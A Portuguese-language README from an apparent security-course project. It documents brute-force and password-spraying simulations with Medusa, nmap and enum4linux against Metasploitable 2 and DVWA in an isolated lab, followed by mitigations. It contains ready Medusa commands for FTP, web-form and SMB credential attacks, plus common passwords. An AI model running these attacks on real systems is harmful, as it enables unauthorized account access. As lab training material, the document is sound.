# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido como parte do desafio de Segurança Ofensiva da DIO, focado na compreensão de testes de autenticação, uso da ferramenta **Medusa** em ambiente controlado (**Kali Linux** + **Metasploitable 2** / **DVWA**) e análise de medidas defensivas.

> **Aviso Legal:** Todo o conteúdo e os comandos documentados neste repositório destinam-se exclusivamente a fins educacionais em ambientes de laboratório isolados e autorizados.

---

## 1. Arquitetura do Ambiente de Laboratório

* **Máquina Atacante:** Kali Linux
* **Máquina Alvo:** Metasploitable 2 (com serviços FTP, SMB e aplicação web DVWA ativos)
* **Configuração de Rede:** VirtualBox em modo *Host-Only* (rede interna isolada, sem exposição à internet)
* **Ferramentas:** `nmap`, `medusa`, `enum4linux`, `smbclient`

---

## 2. Preparação, Reconhecimento e Wordlists

Antes dos testes de autenticação, verifica-se a conectividade e os serviços ativos na máquina alvo (`<IP_ALVO>`):

```bash
nmap -sV -p 21,80,139,445 <IP_ALVO>
```

### Wordlists Utilizadas nos Testes

* **Usuários (`usuarios.txt`):** `admin`, `user`, `msfadmin`, `service`, `postgres`, `guest`
* **Senhas (`senhas.txt`):** `123456`, `password`, `admin`, `msfadmin`, `toor`, `12345678`

---

## 3. Cenários de Teste Simulados

### Cenário A: Força Bruta no Serviço FTP
Teste de combinação entre listas de usuários e senhas contra o serviço FTP (porta 21):

```bash
medusa -h <IP_ALVO> -U usuarios.txt -P senhas.txt -M ftp -t 4
```
* **Validação:** Ao identificar credenciais válidas (ex.: `msfadmin:msfadmin`), valida-se o acesso via `ftp <IP_ALVO>`.

---

### Cenário B: Automação em Formulário Web (DVWA)
Simulação de envio automatizado de credenciais no módulo de login do DVWA utilizando o módulo HTTP do Medusa:

```bash
medusa -h <IP_ALVO> -u admin -P senhas.txt -M http -m DIR:/dvwa/login.php -m FORM:"username=^USER^&password=^PASS^&Login=Login" -m DENY-SIGNAL:"Login failed"
```
* **Observação técnica:** Em formulários protegidos por tokens anti-CSRF ou cookies de sessão específicos, ferramentas dedicadas de proxy ou scripts customizados oferecem maior controle do que o módulo padrão do Medusa.

---

### Cenário C: Enumeração SMB e Password Spraying
Em ambientes corporativos, testar várias senhas por usuário gera bloqueio rápido de contas. O **Password Spraying** evita isso testando **uma única senha comum** contra vários usuários enumerados.

1. **Enumeração de usuários no compartilhamento SMB:**
```bash
enum4linux -U <IP_ALVO>
```

2. **Execução do Password Spraying (senha única para lista de usuários):**
```bash
medusa -h <IP_ALVO> -U usuarios.txt -p "123456" -M smbnt -t 2
```

3. **Validação de acesso ao compartilhamento:**
```bash
smbclient -L //<IP_ALVO> -U msfadmin
```

---

## 4. Limitações Observadas na Ferramenta Medusa

* **Formulários Web Modernos:** Dificuldade nativa para lidar com tokens dinâmicos (CSRF), CAPTCHAs e autenticação multifator (MFA).
* **Bloqueio de Contas (Account Lockout):** Ataques de força bruta tradicionais disparam alertas imediatos em políticas de bloqueio modernas, exigindo abordagens lentas como *password spraying*.
* **Ruído na Rede:** Alto volume de requisições simultâneas facilmente detectado por sistemas IDS/IPS e SIEM.

---

## 5. Medidas de Mitigação e Prevenção

* **Política de Senhas Fortes:** Exigir comprimento mínimo (12+ caracteres) e bloqueio de senhas vazadas ou comuns.
* **Autenticação Multifator (MFA):** Impede o acesso mesmo quando a senha é comprometida.
* **Bloqueio e Atraso Progressivo (Rate Limiting / Account Lockout):** Limitar tentativas falhas consecutivas por IP e por conta (ex.: Fail2Ban em servidores Linux).
* **Proteção Web:** Uso de tokens anti-CSRF, CAPTCHA após falhas de login e Web Application Firewall (WAF).
* **Hardening de Serviços (FTP e SMB):** Desativar FTP em texto claro (substituir por SFTP), restringir acesso anônimo no SMB e desabilitar protocolos legados (SMBv1).
